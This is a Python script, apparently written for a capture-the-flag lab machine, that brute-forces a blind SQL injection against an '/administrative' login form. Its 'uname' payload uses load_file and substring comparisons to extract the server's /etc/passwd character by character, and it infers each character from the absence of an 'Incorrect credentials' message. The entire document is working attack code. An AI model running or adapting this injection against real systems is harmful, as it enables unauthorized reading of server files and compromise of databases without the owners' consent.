#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.175/administrative"
characters = string.ascii_lowercase + string.digits + ":/\n!@#$%^&*()-_=+[]{}|;,.<>?~`'\"\\" + string.ascii_uppercase 

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    file = ""

    p2 = log.progress("/etc/passwd: ")

    for position in range(1, 10000):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select load_file('/etc/passwd')), %d, 1))='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                file += character
                p2.status(file)
                break

if __name__ == '__main__':

    makeRequest()

